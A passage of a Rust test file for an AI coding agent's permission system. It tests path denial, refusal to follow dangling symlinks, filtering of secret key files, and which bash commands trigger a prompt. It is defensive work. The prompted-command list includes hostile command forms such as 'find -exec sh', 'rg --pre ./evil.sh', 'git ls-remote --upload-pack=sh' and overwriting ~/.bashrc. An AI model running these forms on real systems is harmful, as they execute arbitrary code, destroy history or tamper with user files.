        Some(std::path::PathBuf::from("/nonexistent-zs-proj")),
        default_modes(),
    ));
    let tool = crate::agent::tools::FindFilesTool::new(perm, None, 1);
    let mut ctx = rig::tool::ToolContext::new();
    let result = tool
        .call(
            &mut ctx,
            crate::agent::tools::FindFilesArgs {
                pattern: "zerostack-nothing-matches-this".into(),
                path: Some("~/zerostack-permpath-sub".into()),
            },
        )
        .await;
    assert!(result.is_err(), "expected denial, got {result:?}");
}

// --- S5: the write tool never follows a dangling symlink ---

#[cfg(unix)]
#[tokio::test]
async fn write_tool_refuses_dangling_symlink() {
    use rig::tool::Tool;
    let proj = ScratchDir::new("write-proj");
    let outside = ScratchDir::new("write-out");
    let target = outside.path().join("planted.txt");
    let link = proj.path().join("innocent.txt");
    std::os::unix::fs::symlink(&target, &link).unwrap();

    // No permission checker at all: the tool itself must refuse.
    let tool = crate::agent::tools::WriteTool::new(None, None, None);
    let mut ctx = rig::tool::ToolContext::new();
    let result = tool
        .call(
            &mut ctx,
            crate::agent::tools::WriteArgs {
                path: link.to_string_lossy().to_string(),
                content: "pwned".into(),
            },
        )
        .await;
    assert!(result.is_err());
    assert!(!target.exists(), "write must not follow a dangling symlink");
}

#[tokio::test]
async fn grep_and_find_files_skip_individually_denied_files() {
    use rig::tool::Tool;
    let proj = ScratchDir::new("filter-proj");
    std::fs::write(proj.path().join("ok.txt"), "NEEDLE visible").unwrap();
    std::fs::write(proj.path().join("server.key"), "NEEDLE secret").unwrap();
    let config = PermissionConfig {
        read: Some(ToolPerm::Granular(
            [("**/*.key".to_string(), Action::Deny)].into(),
        )),
        ..PermissionConfig::default()
    };
    let perm = shared(checker_in(proj.path(), config, SecurityMode::Yolo));
    let mut ctx = rig::tool::ToolContext::new();

    let grep = crate::agent::tools::GrepTool::new(perm.clone(), None, 100);
    let out = grep
        .call(
            &mut ctx,
            crate::agent::tools::GrepArgs {
                pattern: "NEEDLE".into(),
                path: Some(proj.str()),
                include: None,
                context_lines: None,
            },
        )
        .await
        .unwrap();
    assert!(out.contains("visible"), "{out}");
    assert!(!out.contains("secret"), "{out}");

    let ff = crate::agent::tools::FindFilesTool::new(perm, None, 100);
    let out = ff
        .call(
            &mut ctx,
            crate::agent::tools::FindFilesArgs {
                pattern: ".*".into(),
                path: Some(proj.str()),
            },
        )
        .await
        .unwrap();
    assert!(out.contains("ok.txt"), "{out}");
    assert!(!out.contains("server.key"), "{out}");
}

// --- default bash rules: code-executing / file-writing forms prompt ---

#[test]
fn default_rules_ask_for_code_exec_and_write_forms() {
    for mode in [SecurityMode::Standard, SecurityMode::Guarded] {
        for cmd in [
            "find . -name x -exec sh -c id ;",
            "find . -execdir rm {} +",
            "find . -ok rm {} ;",
            "find . -okdir rm {} ;",
            "find . -delete",
            "find . -fprint /tmp/x",
            "find . -fprintf /tmp/x %p",
            "find . -fls /tmp/x",
            "rg --pre ./evil.sh foo",
            "rg --pre=./evil.sh foo",
            "fd -x rm",
            "fd foo -X rm",
            "fd --exec rm",
            "fd foo --exec-batch rm",
            "fdfind -x rm",
            "sort -o ~/.bashrc f",
            "sort f --output=/tmp/x",
            "git diff --output=/tmp/x",
            "git log -p --output=/tmp/x",
            "git diff --ext-diff",
            "git branch -D main",
            "git branch -d main",
            "git branch --delete main",
            "git branch -m a b",
            "git tag -d v1",
            "git remote add evil https://x",
            "git remote set-url origin https://x",
            "git ls-remote --upload-pack=sh .",
            "git reflog expire --expire=now --all",
        ] {
            let mut checker = make_checker(mode);
            assert_eq!(
                checker.check("bash", cmd),
                CheckResult::Ask,
                "{cmd} in {mode:?}"
            );
        }
    }
}

#[test]
fn default_rules_still_allow_read_only_forms() {
    let mut checker = make_checker(SecurityMode::Guarded);
    for cmd in [
        "find . -name '*.rs'",
        "rg foo src",
        "fd foo",
        "fd -e rs",
        "sort -n f",
        "git diff HEAD~1",
        "git branch",
        "git branch -a",
        "git branch --list feature-d",
        "git tag",
        "git tag -l",
        "git remote -v",
        "git reflog",
    ] {
        assert_eq!(checker.check("bash", cmd), CheckResult::Allowed, "{cmd}");
    }
}

#[test]
fn cp_is_no_longer_default_allowed() {
    let mut checker = make_checker(SecurityMode::Guarded);
    assert_eq!(checker.check("bash", "cp a ~/.bashrc"), CheckResult::Ask);
}
